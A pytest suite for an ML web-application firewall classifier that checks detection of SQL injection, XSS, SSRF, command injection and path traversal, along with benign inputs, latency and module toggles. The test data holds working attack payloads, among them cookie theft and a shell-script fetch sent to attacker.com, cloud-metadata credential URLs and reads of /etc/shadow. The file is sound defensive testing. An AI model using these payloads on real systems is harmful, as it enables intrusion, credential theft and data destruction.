"""
Comprehensive Parametrized Tests for ZoroWAF 6-Class ML Classifier
Covers SQLi, XSS, SSRF, CMDI, Path Traversal, Hard-Negative Benign Traffic,
Latency Guarantees, and Module Toggles.
"""
import pytest
from zorowaf.core.config import config
from zorowaf.ml.classifier import ZoroClassifier, SecurityVerdict


@pytest.fixture(scope="module")
def classifier():
    return ZoroClassifier()


@pytest.mark.parametrize(
    "payload",
    [
        "' OR '1'='1",
        "' OR 1=1 --",
        "admin' --",
        "1' UNION SELECT 1, version(), user() --",
        "-1 UNION ALL SELECT null, table_name, null FROM information_schema.tables--",
        "1' AND (SELECT 1 FROM (SELECT(SLEEP(5)))a)--",
        "1; WAITFOR DELAY '0:0:5'--",
        "1' AND pg_sleep(5)--",
        "1; DROP TABLE users;--",
        "1' AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT version()), 0x7e))--",
    ],
)
def test_sqli_detection(classifier, payload):
    res = classifier.analyze_payload(payload)
    assert res["is_threat"] is True, f"Missed SQLi: {payload}"
    assert res["predicted_class"] == "SQLI", f"Misclassified {payload} as {res['predicted_class']}"
    assert res["threat_score"] >= 0.70
    assert res["verdict"] == SecurityVerdict.BLOCK


@pytest.mark.parametrize(
    "payload",
    [
        "<script>alert(1)</script>",
        "<script>fetch('http://attacker.com/?c='+document.cookie)</script>",
        "<img src=x onerror=alert('XSS')>",
        "<svg onload=alert(document.cookie)>",
        "<body onload=confirm(1)>",
        "<iframe src='javascript:alert(1)'></iframe>",
        "<a href='javascript:alert(1)'>Click</a>",
        "<details open ontoggle=alert(1)>",
        "{{constructor.constructor('alert(1)')()}}",
        "<input autofocus onfocus=prompt(document.domain)>",
    ],
)
def test_xss_detection(classifier, payload):
    res = classifier.analyze_payload(payload)
    assert res["is_threat"] is True, f"Missed XSS: {payload}"
    assert res["predicted_class"] == "XSS", f"Misclassified {payload} as {res['predicted_class']}"
    assert res["threat_score"] >= 0.70
    assert res["verdict"] == SecurityVerdict.BLOCK


@pytest.mark.parametrize(
    "payload",
    [
        "http://169.254.169.254/latest/meta-data/",
        "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
        "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token",
        "http://127.0.0.1:8080/admin",
        "http://localhost:6379/",
        "http://[::1]:8080/metrics",
        "http://10.0.0.1:8080/api/config",
        "http://192.168.1.1/admin.html",
        "file:///etc/passwd",
        "gopher://127.0.0.1:6379/_flushall",
        "dict://127.0.0.1:11211/stat",
    ],
)
def test_ssrf_detection(classifier, payload):
    res = classifier.analyze_payload(payload)
    assert res["is_threat"] is True, f"Missed SSRF: {payload}"
    assert res["predicted_class"] == "SSRF", f"Misclassified {payload} as {res['predicted_class']}"
    assert res["threat_score"] >= 0.70
    assert res["verdict"] == SecurityVerdict.BLOCK


@pytest.mark.parametrize(
    "payload",
    [
        "127.0.0.1; cat /etc/passwd",
        "8.8.8.8 | whoami",
        "test && id",
        "foo || uname -a",
        "$(curl http://attacker.com/shell.sh)",
        "`cat /etc/shadow`",
        "& cmd.exe /c whoami",
        "| powershell.exe -Command Get-Process",
    ],
)
def test_cmdi_detection(classifier, payload):
    res = classifier.analyze_payload(payload)
    assert res["is_threat"] is True, f"Missed CMDI: {payload}"
    assert res["predicted_class"] == "CMDI", f"Misclassified {payload} as {res['predicted_class']}"
    assert res["threat_score"] >= 0.70
    assert res["verdict"] == SecurityVerdict.BLOCK


@pytest.mark.parametrize(
    "payload",
    [
        "../../../../etc/passwd",
        "../../../etc/shadow",
        "..\\..\\..\\..\\windows\\win.ini",
        "....//....//....//etc/passwd",
        "/var/www/html/../../../../etc/passwd",
        "../../../../proc/self/environ",
        "../../../../app/.env",
        "../../.git/config",
    ],
)
def test_path_traversal_detection(classifier, payload):
    res = classifier.analyze_payload(payload)
    assert res["is_threat"] is True, f"Missed PATH_TRAVERSAL: {payload}"
    assert res["predicted_class"] == "PATH_TRAVERSAL", f"Misclassified {payload} as {res['predicted_class']}"
    assert res["threat_score"] >= 0.70
    assert res["verdict"] == SecurityVerdict.BLOCK


@pytest.mark.parametrize(
    "payload",
    [
        "best wireless headphones for programming",
        "42",
        "john.doe@example.com",
        "O'Connor",
        "O'Reilly Media Programming Books",
        "Suite 400, 742 Evergreen Terrace, Springfield, OR 97477",
        "https://example.com/products/view/100",
        "https://api.github.com/repos/fastapi/fastapi",
        "How to optimize SELECT queries in PostgreSQL?",
        "learn how to prevent cross-site scripting attacks",
        "total = price * quantity + tax",
        "x > 10 and y < 20",
        '{"username": "dev_alex", "theme": "system", "email_alerts": true}',
        "/api/v2/products?limit=25&offset=50&sort=created_at:desc",
    ],
)
def test_benign_and_hard_negatives(classifier, payload):
    res = classifier.analyze_payload(payload)
    assert res["is_threat"] is False, f"False positive on benign: {payload} -> {res}"
    assert res["predicted_class"] == "BENIGN"
    assert res["verdict"] == SecurityVerdict.ALLOW


def test_inference_latency(classifier):
    # Warm-up the full ML pipeline (bypassing fast-path)
    classifier.analyze_payload("warmup ' OR '1'='1")
    latencies = [classifier.analyze_payload("' OR '1'='1")["latency_ms"] for _ in range(20)]
    avg_latency = sum(latencies) / len(latencies)
    assert avg_latency < 5.0, f"Average latency too high: {avg_latency:.3f} ms"


def test_module_toggle_respects_config(classifier):
    orig = config.ENABLE_SQLI_DETECTION
    try:
        config.ENABLE_SQLI_DETECTION = False
        res = classifier.analyze_payload("' OR '1'='1")
        assert res["is_threat"] is False
        assert res["verdict"] == SecurityVerdict.ALLOW
    finally:
        config.ENABLE_SQLI_DETECTION = orig
